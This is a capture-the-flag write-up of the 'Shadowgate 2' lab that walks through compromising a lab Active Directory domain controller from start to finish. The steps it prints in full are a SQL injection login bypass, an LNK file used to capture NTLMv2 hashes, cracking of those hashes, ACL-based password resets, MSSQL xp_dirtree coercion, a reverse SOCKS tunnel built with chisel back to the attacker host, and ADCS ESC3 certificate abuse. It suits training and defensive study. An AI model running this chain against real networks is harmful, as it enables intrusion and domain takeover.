# HackSmarter Shadowgate 2 By Syntropy Security

## Executive Summary

This engagement targeted `10.0.27.87` (`SG-DC01.shadowgate.local`) in the `shadowgate.local` Active Directory domain, starting from an unauthenticated web portal and ending with domain Administrator access and both flags. The public site exposed an internal developer upload portal on `dev.shadowgate.local`, where a SQL injection in the login form returned a session as `mitch.r`. Uploading a crafted LNK file caused the target to authenticate to my SMB listener, which gave me the NetNTLMv2 hash for `mitch.r` and, after an offline crack, the password `snitch1993`. From there I followed a chain of Active Directory permissions and credentials through `milo.w`, `svc_mssql`, `bogdan.r`, `oscar.m`, and `sam.h`, coercing MSSQL authentication and abusing an ADCS ESC3 enrollment-agent template to obtain a certificate for `Administrator`. The final flag values are redacted as `<USER_FLAG_REDACTED>` and `<ROOT_FLAG_REDACTED>`.

## Background

Shadowgate 2 is a Windows Server 2019 domain controller at `10.0.27.87` named `SG-DC01.shadowgate.local` in the `shadowgate.local` domain. The host runs IIS 10.0, Microsoft SQL Server 2019, SMB, WinRM, RDP, and an ADCS certificate authority named `Shadowgate-CA`. The public website is a brochure for ShadowGate, while the internal `dev.shadowgate.local` portal provides authenticated file uploads that sync into a share on the domain controller. The domain contains a certificate template called `Shadowgate-EnrollmentAgent` with the Certificate Request Agent EKU, which becomes the final escalation path once I restore the account that can enroll in it.

```mermaid
flowchart TD
    Web["dev.shadowgate.local login"] -->|"SQL injection"| Upload["Upload clickMe.lnk"]
    Upload -->|"Responder NTLMv2 capture"| Mitch["mitch.r:snitch1993"]
    Mitch -->|"ForceChangePassword"| Milo["milo.w:Shadowgate2!2026"]
    Milo -->|"WriteOwner then GenericAll"| Svc["svc_mssql:Shadowgate2!2026"]
    Svc -->|"xp_dirtree coercion"| Bogdan["bogdan.r:bogdan0126"]
    Bogdan -->|"GenericAll and clear logonHours"| Oscar["oscar.m:Shadowgate2!2026"]
    Oscar -->|"Restore and reset"| Sam["sam.h:Shadowgate2!2026"]
    Sam -->|"ESC3 enrollment agent and on-behalf-of"| Admin["Administrator:Shadowgate2!2026"]
    Admin -->|"WinRM"| Root["root.txt"]
```

## Contents

1. Recon
2. SQL Injection Discovery
3. LNK, Responder, and `mitch.r`
4. BloodHound and the ACL Chain to `svc_mssql`
5. MSSQL Coercion and `bogdan.r`
6. `oscar.m` and `user.txt`
7. Recycle Bin and Restoring `sam.h`
8. Chisel Reverse SOCKS and ADCS ESC3
9. LDAP Shell, WinRM, and `root.txt`

## Environment Setup

I used Kali Linux on `tun0` with the attacker address `10.200.150.159`. I exported the target values for convenience and added the domain controller and virtual host names to `/etc/hosts`.

```bash
export IP=10.0.27.87
export LHOST=10.200.150.159
export DOMAIN=shadowgate.local
echo '10.0.27.87 SG-DC01.shadowgate.local shadowgate.local dev.shadowgate.local' | sudo tee -a /etc/hosts
```

The tooling for the walkthrough came from the standard Kali repositories and `pipx`.

```bash
sudo apt update
sudo apt install -y nmap rustscan ffuf responder hashcat proxychains4 bloodhound
pipx install netexec
pipx install bloodyad
pipx install certipy-ad
```

## 1. Recon

I started with a full TCP scan of `10.0.27.87` using RustScan, which passed the discovered ports to Nmap for service and script detection.

```bash
rustscan -a 10.0.27.87 -- -sC -sV -Pn -oN recon/nmap.txt
```

The scan returned 25 open TCP ports:

<pre>
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: shadowgate.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: shadowgate.local, Site: Default-First-Site-Name)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: shadowgate.local, Site: Default-First-Site-Name)
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49670/tcp open  msrpc         Microsoft Windows RPC
49674/tcp open  msrpc         Microsoft Windows RPC
49714/tcp open  msrpc         Microsoft Windows RPC
49716/tcp open  msrpc         Microsoft Windows RPC
54311/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
</pre>

The port set immediately identified a domain controller: DNS on 53, Kerberos on 88, LDAP and Global Catalog on 389, 3268, and 3269, SMB on 445, and the .NET message framing service on 9389. IIS 10.0 sat on port 80 with the title ShadowGate | Advanced Cyber Security Solutions and the risky TRACE method enabled. Nmap also reported SMB signing enabled and required, the computer name `SG-DC01`, the domain `shadowgate.local`, WinRM on 5985, RDP on 3389, and MSSQL 2019 listening on both 1433 and 54311. The LDAP certificate was issued by `Shadowgate-CA`, which told me ADCS was present before I touched the domain.

I opened `http://10.0.27.87` in a browser and found the public ShadowGate site.

<p align="center">
  <img src="images/01-Webpage.png" width="1000" alt="ShadowGate homepage at http://10.0.27.87">
  <br>
  <sub><i>Browser: the public ShadowGate site on IIS 10.0.</i></sub>
</p>

The navigation linked to `/our-team.html`, which listed staff names and roles. I browsed the page and collected the names for a username list: Sam Hedges, Daniel Ramus, Ryan James, Mitch Ressek, Bogdan Radzik, Milo Weis, and Oscar Mazerath. Sam's card mentioned that he had moved on from the team and listed PKI management, CA administration, and Enrollment Agent as his areas, which lined up with the certificate authority I had seen in the scan.

<p align="center">
  <img src="images/02-Username-Enum-web.png" width="900" alt="Team page showing Sam Hedges, Daniel Ramus, and Ryan James with roles">
  <br>
  <sub><i>Browser: the first row of staff cards gave me Sam Hedges, Daniel Ramus, and Ryan James.</i></sub>
</p>

<p align="center">
  <img src="images/03-Username-Enum-Web.png" width="900" alt="Team page showing Mitch Ressek, Bogdan Radzik, Milo Weis, and Oscar Mazerath">
  <br>
  <sub><i>Browser: the second row gave me Mitch Ressek, Bogdan Radzik, Milo Weis, and Oscar Mazerath.</i></sub>
</p>

The names mapped to the candidate usernames in `loot/usernames.txt`: `mitch.r`, `milo.w`, `bogdan.r`, `oscar.m`, `sam.h`, `daniel.r`, and `ryan.j`. The public site itself was a static brochure with no login, so I looked for virtual hosts using `ffuf` with the `Host` header and the SecLists subdomain list, filtering the baseline response by word count.

```bash
ffuf -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -H 'Host: FUZZ.shadowgate.local' -u http://shadowgate.local -fw 23964 -o recon/vhosts2.txt
```

One host matched:

<pre>
dev [Status: 200, Size: 14924, Words: 4761, Lines: 425]
</pre>

I added `dev.shadowgate.local` to my hosts file and opened it. The page was a ShadowGate Dev Security Portal with a login form titled Dev File Upload Portal, fields for username and password, and a list of planned features that included a secure file upload system.

<p align="center">
  <img src="images/04-dev-portal-found-webpng.png" width="900" alt="The dev.shadowgate.local Dev File Upload Portal login page">
  <br>
  <sub><i>Browser: ffuf found dev.shadowgate.local, which hosts the internal developer portal.</i></sub>
</p>

## 2. SQL Injection Discovery

The dev portal login form accepted a username and a password and posted back to the same page. I placed the following payload in the username field, with any password in the password box:

```text
admin' or 1=1-- -
```

Note: this payload is what worked; intermediate probes are not preserved in the session transcript.

The username field with the payload is shown here:

<p align="center">
  <img src="images/05-SQli-login-web.png" width="420" alt="Dev portal login form with admin' or 1=1-- - entered in the username field">
  <br>
  <sub><i>Browser: the SQL injection payload in the username field of the dev portal login.</i></sub>
</p>

Submitting the form bypassed the login check and returned a session as `mitch.r`, with the header showing `SG-DC01 Connection Active`. The authenticated page loaded at `/upload/upload.aspx`.

<p align="center">
  <img src="images/06-Dev-portal-login-success.png" width="900" alt="Authenticated dev portal showing mitch.r and the upload form">
  <br>
  <sub><i>Browser: the SQL injection returned a session as mitch.r and exposed the upload form.</i></sub>
</p>

The authenticated page was an upload form that accepted all formats up to 2GB. It listed two storage locations for every file: `C:\dev\[filename]` on the local development server and `\\SG-DC01\dev$\[filename]` on the domain controller, synchronized in real time. That second path explained how a file uploaded through IIS could land on the domain controller and be available to a domain user.

## 3. LNK, Responder, and `mitch.r`

Before sending anything malicious, I uploaded a harmless `flag.txt` through the form to confirm the write path. The page returned `Upload successful! File saved to: C:\dev\flag.txt`.

<p align="center">
  <img src="images/07-Uploading-generic-flagtxt-file.png" width="450" alt="Upload form reporting Upload successful File saved to C:\dev\flag.txt">
  <br>
  <sub><i>Browser: a test upload confirmed the portal wrote files to C:\dev and synced them to the domain controller.</i></sub>
</p>

Because the portal accepted any file type, I generated a shortcut whose icon path pointed back at my SMB listener. The file I used was `clickMe.lnk`. Inspecting its strings showed the target share and icon path:

```bash
strings -a 'LNK Files/clickMe.lnk'
```

<pre>
\\10.200.150.159\X
\\10.200.150.159\x\lnk_161.ico
</pre>

When Windows resolved that icon or share path, it would authenticate over SMB to `10.200.150.159`. I started Responder on `tun0` to catch the NTLMv2 handshake.

```bash
sudo responder -I tun0 -wrv
```

I selected `clickMe.lnk` in the portal while Responder was listening.

<p align="center">
  <img src="images/08-lnk-upload-responder-waiting.png" width="500" alt="Upload form with clickMe.lnk selected while Responder is waiting">
  <br>
  <sub><i>Browser: clickMe.lnk selected for upload while Responder listens on tun0.</i></sub>
</p>

After I submitted the LNK, the portal synced it to `\\SG-DC01\dev$`, and a domain user opened it. Responder logged an SMB authentication from the domain controller as `SHADOWGATE\mitch.r`.

<pre>
[SMB] NTLMv2-SSP Client   : 10.0.27.87
[SMB] NTLMv2-SSP Username : SHADOWGATE\mitch.r
</pre>

<p align="center">
  <img src="images/09-Responder-Ntlmv2-hash-mitchr.png" width="1100" alt="Responder output showing an NTLMv2 hash from 10.0.27.87 for SHADOWGATE\mitch.r">
  <br>
  <sub><i>Responder: the uploaded LNK produced an NTLMv2 hash for SHADOWGATE\mitch.r.</i></sub>
</p>

I saved the captured hash to `loot/mitchr.hash` and ran Hashcat in mode 5600 against `rockyou.txt`. The password cracked to `snitch1993`.

```bash
hashcat -m 5600 loot/mitchr.hash /usr/share/wordlists/rockyou.txt
cat loot/mitchr.pw
```

<pre>
snitch1993
</pre>

That gave me my first domain credential: `SHADOWGATE\mitch.r:snitch1993`.

## 4. BloodHound and the ACL Chain to `svc_mssql`

I first confirmed the cracked password worked against SMB.

```bash
nxc smb 10.0.27.87 -u mitch.r -p snitch1993 -d shadowgate.local
```

<pre>
SMB                      10.0.27.87      445    SG-DC01          [*] Windows 10 / Server 2019 Build 17763 x64 (name:SG-DC01) (domain:shadowgate.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB                      10.0.27.87      445    SG-DC01          [+] shadowgate.local\mitch.r:snitch1993
</pre>

<p align="center">
  <img src="images/12-nxc-mitchr-auth-success.png" width="1050" alt="NetExec SMB authentication as shadowgate.local\mitch.r with password snitch1993">
  <br>
  <sub><i>NetExec: the cracked password for mitch.r authenticated successfully over SMB.</i></sub>
</p>

I collected BloodHound data for the domain and searched outward from `mitch.r`. The graph showed two outbound `ForceChangePassword` edges, one to `milo.w` and one to `ryan.j`. `ForceChangePassword` gives `mitch.r` the right to reset the target user's password without knowing the current one. I followed the `milo.w` edge because the `ryan.j` branch did not lead to the credential chain I had already seen on the staff page.

<p align="center">
  <img src="images/10-Bloodhound-mitchr-outbound-controls.png" width="1100" alt="BloodHound graph showing mitch.r with ForceChangePassword edges to milo.w and ryan.j">
  <br>
  <sub><i>BloodHound: mitch.r held ForceChangePassword over both milo.w and ryan.j.</i></sub>
</p>

I reset `milo.w` from `mitch.r` with BloodyAD, setting the new password to `Shadowgate2!2026`.

```bash
bloodyad --host 10.0.27.87 -d shadowgate.local -u mitch.r -p snitch1993 set password milo.w Shadowgate2!2026
```

<pre>
[+] Password changed successfully!
</pre>

<p align="center">
  <img src="images/13-bloodyad-milo-password-changed.png" width="900" alt="BloodyAD set password milo.w output confirming Password changed successfully">
  <br>
  <sub><i>BloodyAD: ForceChangePassword allowed a password reset for milo.w.</i></sub>
</p>

BloodHound showed `milo.w` had a `WriteOwner` edge to `svc_mssql`. `WriteOwner` lets `milo.w` take ownership of the `svc_mssql` object, and ownership in turn made it possible to grant `milo.w` full control over that account. I made `milo.w` the owner first.

```bash
bloodyad --host 10.0.27.87 -d shadowgate.local -u milo.w -p Shadowgate2!2026 set owner svc_mssql milo.w
```

<pre>
[+] Old owner S-1-5-21-2396436576-3267128377-3646372360-512 is now replaced by milo.w on svc_mssql
</pre>

<p align="center">
  <img src="images/14-bloodyad-milo-owner-svc-mssql.png" width="1000" alt="BloodyAD set owner svc_mssql milo.w output showing the owner replacement">
  <br>
  <sub><i>BloodyAD: milo.w became the owner of the svc_mssql account.</i></sub>
</p>

<p align="center">
  <img src="images/11-BH-milo-writeowner-sqlsvc.png" width="1100" alt="BloodHound graph showing milo.w with a WriteOwner edge to svc_mssql">
  <br>
  <sub><i>BloodHound: milo.w had WriteOwner over svc_mssql.</i></sub>
</p>

`GenericAll` grants `milo.w` full control of `svc_mssql`, which includes the right to reset its password. I added that permission, then reset the `svc_mssql` password to `Shadowgate2!2026`.

```bash
bloodyad --host 10.0.27.87 -d shadowgate.local -u milo.w -p Shadowgate2!2026 add genericAll svc_mssql milo.w
bloodyad --host 10.0.27.87 -d shadowgate.local -u milo.w -p Shadowgate2!2026 set password svc_mssql Shadowgate2!2026
```

<pre>
[+] milo.w has now GenericAll on svc_mssql
[+] Password changed successfully!
</pre>

<p align="center">
  <img src="images/15-bloodyad-milo-genericall-svc-mssql.png" width="950" alt="BloodyAD add genericAll svc_mssql milo.w output">
  <br>
  <sub><i>BloodyAD: GenericAll was granted to milo.w on svc_mssql.</i></sub>
</p>

<p align="center">
  <img src="images/16-bloodyad-svc-mssql-password-changed.png" width="900" alt="BloodyAD set password svc_mssql output confirming Password changed successfully">
  <br>
  <sub><i>BloodyAD: GenericAll permitted a password reset for svc_mssql.</i></sub>
</p>

I now had the credentials `shadowgate.local\svc_mssql:Shadowgate2!2026` and a service account that could log into MSSQL.

## 5. MSSQL Coercion and `bogdan.r`

BloodHound did not show the next hop from `svc_mssql`, so I turned to the SQL Server service on port 1433. To coerce the SQL service account into authenticating to me, I started an SMB listener that served the `loot` directory as a share named `shadow`, logging the session to `loot/bogdan-capture.log`.

```bash
sudo impacket-smbserver shadow /home/kali/Documents/Hacksmarter/Shadowgate-2/loot -smb2support -debug > loot/bogdan-capture.log 2>&1
```

With the listener running, I authenticated to MSSQL as `svc_mssql` and used `xp_dirtree` to make SQL Server reach back to my SMB share.

```bash
nxc mssql 10.0.27.87 -u svc_mssql -p 'Shadowgate2!2026' -d shadowgate.local -q "EXEC master..xp_dirtree '\\\\10.200.150.159\\shadow';"
```

<pre>
MSSQL                    10.0.27.87      1433   SG-DC01          [*] Windows 10 / Server 2019 Build 17763 (name:SG-DC01) (domain:shadowgate.local) (EncryptionReq:False)
MSSQL                    10.0.27.87      1433   SG-DC01          [+] shadowgate.local\svc_mssql:Shadowgate2!2026
</pre>

<p align="center">
  <img src="images/17-mssql-xp-dirtree-capture-bogdan.png" width="1100" alt="NetExec MSSQL command running xp_dirtree against the SMB listener as svc_mssql">
  <br>
  <sub><i>NetExec: svc_mssql authenticated to MSSQL and executed xp_dirtree against 10.200.150.159.</i></sub>
</p>

The SMB listener recorded an incoming connection from `10.0.27.87` and an NTLM authentication as `SHADOWGATE\bogdan.r`.

<pre>
[*] Incoming connection (10.0.27.87,50540)
[*] AUTHENTICATE_MESSAGE (SHADOWGATE\bogdan.r,SG-DC01)
[*] User SG-DC01\bogdan.r authenticated successfully
</pre>

I extracted the NetNTLMv2 response into `loot/bogdan.ntlmv2` and ran Hashcat in mode 5600 against `rockyou.txt`. The password cracked to `bogdan0126` at 66.52% progress.

```bash
sort -u <(grep -oE '[^:[:space:]]+::[^:]+:[0-9A-Fa-f]{16}:[0-9A-Fa-f]{32}:[0-9A-Fa-f]+' loot/bogdan-capture.log) > loot/bogdan.ntlmv2
hashcat -m 5600 loot/bogdan.ntlmv2 /usr/share/wordlists/rockyou.txt --force
hashcat -m 5600 loot/bogdan.ntlmv2 /usr/share/wordlists/rockyou.txt --show
```

<pre>
Status: Cracked
Hash.Mode: 5600 (NetNTLMv2)
Recovered: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress: 9541632/14344385 (66.52%)
Candidates: boglane -> bogabong
BOGDAN.R::SHADOWGATE:aaaaaaaaaaaaaaaa:be144ede5c71ed28f326c3de8a6e563b:0101000000000000800c80ee3293dd018811c86e54897632000000000200100048004d004600510057005500410053000400100048004d00460051005700550041005300010010005800580047004f004600480044005900030010005800580047004f00460048004400590007000800800c80ee3293dd01060004000200000008003000300000000000000000000000003000005c1b32fe74a01ef0e2c8d946621e1a888b149e0ed40af6e376ef5c482cf282760a001000000000000000000000000000000000000900260063006900660073002f00310030002e003200300030002e003100350030002e003100350039000000000000000000:bogdan0126
</pre>

The recovered credential was `SHADOWGATE\bogdan.r:bogdan0126`.

<p align="center">
  <img src="images/18-hashcat-crack-bogdan.png" width="1400" alt="Hashcat session cracking the bogdan.r NetNTLMv2 hash with rockyou.txt">
  <br>
  <sub><i>Hashcat: the captured bogdan.r NetNTLMv2 hash cracked to bogdan0126.</i></sub>
</p>

## 6. `oscar.m` and `user.txt`

BloodHound showed that `bogdan.r` held `GenericAll` over `oscar.m`, which gave me the rights to inspect the account and reset its password. The `oscar.m` account had restricted `logonHours`, so I checked the attribute first and then cleared it over WinRM before attempting a new logon.

```bash
nxc winrm 10.0.27.87 -u bogdan.r -p bogdan0126 -d shadowgate.local -X "Get-ADUser -Identity 'oscar.m' -Properties logonHours | Select-Object -ExpandProperty logonHours"
nxc winrm 10.0.27.87 -u bogdan.r -p bogdan0126 -d shadowgate.local -X "Set-ADUser -Identity 'oscar.m' -Clear 'logonHours'"
```

<pre>
WINRM                    10.0.27.87      5985   SG-DC01          [+] shadowgate.local\bogdan.r:bogdan0126 (Pwn3d!)
WINRM                    10.0.27.87      5985   SG-DC01          [+] Executed command (shell type: powershell)
</pre>

I reset the `oscar.m` password to `Shadowgate2!2026` as `bogdan.r`.

```bash
bloodyad --host 10.0.27.87 -d shadowgate.local -u bogdan.r -p bogdan0126 set password oscar.m Shadowgate2!2026
```

<pre>
[+] Password changed successfully!
</pre>

<p align="center">
  <img src="images/20-bloodyad-oscar-password-changed.png" width="950" alt="BloodyAD set password oscar.m output confirming Password changed successfully">
  <br>
  <sub><i>BloodyAD: bogdan.r reset the oscar.m password.</i></sub>
</p>

With `logonHours` cleared and the password known, I authenticated over WinRM as `oscar.m` and read `C:\Users\oscar.m\Desktop\user.txt`.

```bash
nxc winrm 10.0.27.87 -u oscar.m -p 'Shadowgate2!2026' -d shadowgate.local -x "type C:\Users\oscar.m\Desktop\user.txt"
```

<pre>
WINRM                    10.0.27.87      5985   SG-DC01          [+] shadowgate.local\oscar.m:Shadowgate2!2026 (Pwn3d!)
WINRM                    10.0.27.87      5985   SG-DC01          <USER_FLAG_REDACTED>
</pre>

<p align="center">
  <img src="images/21-winrm-oscar-user-flag.png" width="1200" alt="NetExec WinRM session as oscar.m returning the user.txt flag">
  <br>
  <sub><i>NetExec: the oscar.m WinRM session returned user.txt.</i></sub>
</p>

The user flag was `<USER_FLAG_REDACTED>`.

## 7. Recycle Bin and Restoring `sam.h`

The staff page had listed Sam Hedges as the employee who handled PKI and Enrollment Agent duties, which made `sam.h` the obvious account to look for before attacking ADCS. The account had been deleted, but it was still recoverable from the Active Directory Recycle Bin, and `oscar.m` had the rights needed to restore it. I restored `sam.h` with BloodyAD.

```bash
bloodyad --host 10.0.27.87 -d shadowgate.local -u oscar.m -p Shadowgate2!2026 set restore sam.h
```

<pre>
[+] sam.h has been restored successfully under CN=sam.h,CN=Users,DC=shadowgate,DC=local
</pre>

<p align="center">
  <img src="images/22-bloodyad-restore-samh.png" width="1000" alt="BloodyAD set restore sam.h output showing the account restored under CN=sam.h,CN=Users,DC=shadowgate,DC=local">
  <br>
  <sub><i>BloodyAD: sam.h was restored from the AD Recycle Bin.</i></sub>
</p>

The restored account had no usable password, so I reset it to `Shadowgate2!2026` as `oscar.m`.

```bash
bloodyad --host 10.0.27.87 -d shadowgate.local -u oscar.m -p Shadowgate2!2026 set password sam.h Shadowgate2!2026
```

<pre>
[+] Password changed successfully!
</pre>

<p align="center">
  <img src="images/23-bloodyad-samh-password-changed.png" width="950" alt="BloodyAD set password sam.h output confirming Password changed successfully">
  <br>
  <sub><i>BloodyAD: the restored sam.h account was given a known password.</i></sub>
</p>

That gave me `SHADOWGATE\sam.h:Shadowgate2!2026`, the account with enrollment rights on the certificate template I needed.

## 8. Chisel Reverse SOCKS and ADCS ESC3

The certificate authority RPC and enrollment endpoints were not reachable directly from the VPN, so I staged a Windows build of Chisel on the domain controller and used it to build a reverse SOCKS tunnel. The SMB share from the MSSQL step was still running and serving the `loot` directory, which already contained `chisel.exe`. I copied the binary to `C:\Windows\Temp` over WinRM as `oscar.m`.

```bash
nxc winrm 10.0.27.87 -u oscar.m -p 'Shadowgate2!2026' -d shadowgate.local -X 'Copy-Item -Path "\\10.200.150.159\shadow\chisel.exe" -Destination "C:\Windows\Temp\chisel.exe" -Force'
```

<pre>
WINRM                    10.0.27.87      5985   SG-DC01          [+] shadowgate.local\oscar.m:Shadowgate2!2026 (Pwn3d!)
WINRM                    10.0.27.87      5985   SG-DC01          [+] Executed command (shell type: powershell)
</pre>

<p align="center">
  <img src="images/24-chisel-stage-target.png" width="1200" alt="NetExec WinRM command copying chisel.exe from the SMB share to C:\Windows\Temp on the target">
  <br>
  <sub><i>NetExec: chisel.exe was copied from the SMB share to C:\Windows\Temp\chisel.exe.</i></sub>
</p>

I started the Chisel server on my Kali host with reverse tunnelling enabled on port 443, then launched the client on the domain controller with `R:socks`.

```bash
chisel server -p 443 --reverse
```

```bash
nxc winrm 10.0.27.87 -u oscar.m -p 'Shadowgate2!2026' -d shadowgate.local -X "Start-Process -FilePath 'C:\Windows\Temp\chisel.exe' -ArgumentList 'client','10.200.150.159:443','R:socks' -WindowStyle Hidden"
```

The server log confirmed that the reverse tunnel came up and exposed a SOCKS listener on `127.0.0.1:1080`.

<pre>
2026/12/23 23:14:26 server: Reverse tunnelling enabled
2026/12/23 23:14:26 server: Listening on http://0.0.0.0:443
2026/12/23 23:14:58 server: session#2: Open (user=- addr=10.0.27.87:50575 remotes=R:127.0.0.1:1080:socks)
2026/12/23 23:14:58 server: session#2: tun: proxy#R:127.0.0.1:1080=>socks: Listening
</pre>

I created a local `proxychains.conf` in the working directory and confirmed that port 1080 was listening.

```bash
cat << 'EOF' > proxychains.conf
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
EOF
ss -ltnp 'sport = :1080'
```

<pre>
State  Recv-Q Send-Q Local Address:Port Peer Address:PortProcess
LISTEN 0      4096       127.0.0.1:1080      0.0.0.0:*    users:(("chisel",pid=87159,fd=7))
</pre>

<p align="center">
  <img src="images/25-chisel-reverse-socks-1080.png" width="1100" alt="ss output showing chisel listening on 127.0.0.1:1080 alongside proxychains config and chisel server log">
  <br>
  <sub><i>Terminal: chisel exposed a reverse SOCKS proxy on 127.0.0.1:1080 and the proxychains config pointed at it.</i></sub>
</p>

With the tunnel running, I enumerated ADCS as `sam.h` over LDAP. Certipy found the `Shadowgate-CA` certificate authority and the `Shadowgate-EnrollmentAgent` template, which had `Enrollment Agent` set to true, the `Certificate Request Agent` extended key usage, and enrollment rights for `sam.h`. Certipy flagged the template as ESC3. The same output also showed an ESC7 `ManageCA` permission for `sam.h`, but ESC3 was the direct path to a certificate for another user.

```bash
certipy-ad find -u sam.h@shadowgate.local -p 'Shadowgate2!2026' -dc-ip 10.0.27.87 -dc-host SG-DC01.shadowgate.local -ldap-scheme ldap -vulnerable -stdout
```

<pre>
Certificate Authorities
    CA Name                             : Shadowgate-CA
    DNS Name                            : SG-DC01.shadowgate.local
    [+] Vulnerabilities
      ESC7                              : User has dangerous permissions.
Certificate Templates
    Template Name                       : Shadowgate-EnrollmentAgent
    Enabled                             : True
    Enrollment Agent                    : True
    Extended Key Usage                  : Certificate Request Agent
    [+] User Enrollable Principals      : SHADOWGATE.LOCAL\sam.h
    [!] Vulnerabilities
      ESC3                              : Template has Certificate Request Agent EKU set.
</pre>

<p align="center">
  <img src="images/26-certipy-find-esc3-enrollment-agent.png" width="1000" alt="Certipy find output showing Shadowgate-CA and the Shadowgate-EnrollmentAgent template flagged ESC3">
  <br>
  <sub><i>Certipy: the Shadowgate-EnrollmentAgent template was vulnerable to ESC3 and enrollable by sam.h.</i></sub>
</p>

I used the enrollment-agent certificate to request an enrollment-agent certificate for `sam.h` through the SOCKS proxy, with `-dynamic-endpoint` so Certipy could follow the RPC endpoint returned by the CA.

```bash
proxychains4 -f $PWD/proxychains.conf certipy-ad req -u sam.h@shadowgate.local -p 'Shadowgate2!2026' -dc-ip 10.0.27.87 -dc-host SG-DC01.shadowgate.local -ca 'Shadowgate-CA' -template 'Shadowgate-EnrollmentAgent' -ldap-scheme ldap -dynamic-endpoint
```

<pre>
[*] Request ID is 6
[*] Successfully requested certificate
[*] Got certificate with UPN 'sam.h@shadowgate.local'
[*] Certificate object SID is 'S-1-5-21-2396436576-3267128377-3646372360-1114'
[*] Saving certificate and private key to 'sam.h.pfx'
[*] Wrote certificate and private key to 'sam.h.pfx'
</pre>

<p align="center">
  <img src="images/27-certipy-esc3-enroll-agent-cert.png" width="1250" alt="Proxied Certipy request for the Shadowgate-EnrollmentAgent template saving sam.h.pfx">
  <br>
  <sub><i>Certipy: the proxied request returned the enrollment-agent certificate as sam.h.pfx.</i></sub>
</p>

Next I used that enrollment-agent certificate with `-on-behalf-of` to request a certificate for `SHADOWGATE\Administrator` from the `User` template.

```bash
proxychains4 -f $PWD/proxychains.conf certipy-ad req -u sam.h@shadowgate.local -p 'Shadowgate2!2026' -dc-ip 10.0.27.87 -dc-host SG-DC01.shadowgate.local -ca 'Shadowgate-CA' -template 'User' -pfx sam.h.pfx -on-behalf-of 'SHADOWGATE\Administrator' -ldap-scheme ldap -dynamic-endpoint
```

<pre>
[*] Request ID is 7
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@shadowgate.local'
[*] Certificate object SID is 'S-1-5-21-2396436576-3267128377-3646372360-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
</pre>

<p align="center">
  <img src="images/28-certipy-on-behalf-of-administrator.png" width="1300" alt="Proxied Certipy request on behalf of SHADOWGATE\Administrator saving administrator.pfx">
  <br>
  <sub><i>Certipy: ESC3 on-behalf-of enrollment returned a certificate with the Administrator SID as administrator.pfx.</i></sub>
</p>

With `administrator.pfx` written to disk, I no longer needed the SOCKS proxy for the remaining steps because the LDAP and WinRM ports were directly reachable.

## 9. LDAP Shell, WinRM, and `root.txt`

I tried to convert the certificate into a Kerberos ticket first with Certipy's default PKINIT path.

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.27.87
```

<pre>
KDC_ERR_PADATA_TYPE_NOSUPP
</pre>

`KDC_ERR_PADATA_TYPE_NOSUPP` means the domain controller rejected PKINIT pre-authentication because it does not support the certificate-based pre-authentication data type used for smart-card logon. The certificate itself was valid, and the same PFX could still authenticate over LDAP, so I used Certipy's LDAP shell fallback instead. I prepared a command file that changes the `Administrator` password to `Shadowgate2!2026`, then passed it to `certipy-ad auth` with both `-ldap-shell` and `-ldap-scheme ldap`.

```bash
printf 'change_password Administrator Shadowgate2!2026\nquit\n' > certipy-ldap.txt
certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.27.87 -ldap-shell -ldap-scheme ldap < certipy-ldap.txt
```

<pre>
[*] Certificate identities:
[*]     SAN UPN: 'Administrator@shadowgate.local'
[*]     Security Extension SID: 'S-1-5-21-2396436576-3267128377-3646372360-500'
[*] Connecting to 'ldap://10.0.27.87:389'
[*] Authenticated to '10.0.27.87' as: 'u:SHADOWGATE\\Administrator'
# Got User DN: CN=Administrator,CN=Users,DC=shadowgate,DC=local
Attempting to set new password of: Shadowgate2!2026
Password changed successfully!
</pre>

<p align="center">
  <img src="images/29-certipy-ldap-shell-admin-password.png" width="1100" alt="Certipy LDAP shell authenticating with administrator.pfx and changing the Administrator password">
  <br>
  <sub><i>Certipy: the LDAP shell authenticated with the forged certificate and reset the Administrator password.</i></sub>
</p>

I authenticated to WinRM as `Administrator` with the new password and read `C:\Users\Administrator\Desktop\root.txt`.

```bash
nxc winrm 10.0.27.87 -u Administrator -p 'Shadowgate2!2026' -d shadowgate.local -x "type C:\Users\Administrator\Desktop\root.txt"
```

<pre>
WINRM                    10.0.27.87      5985   SG-DC01          [+] shadowgate.local\Administrator:Shadowgate2!2026 (Pwn3d!)
WINRM                    10.0.27.87      5985   SG-DC01          <ROOT_FLAG_REDACTED>
</pre>

<p align="center">
  <img src="images/30-winrm-admin-root-flag.png" width="1200" alt="NetExec WinRM session as Administrator returning the root.txt flag">
  <br>
  <sub><i>NetExec: the Administrator WinRM session returned root.txt.</i></sub>
</p>

The root flag was `<ROOT_FLAG_REDACTED>`. For a final verification I read both flags again with their respective accounts.

```bash
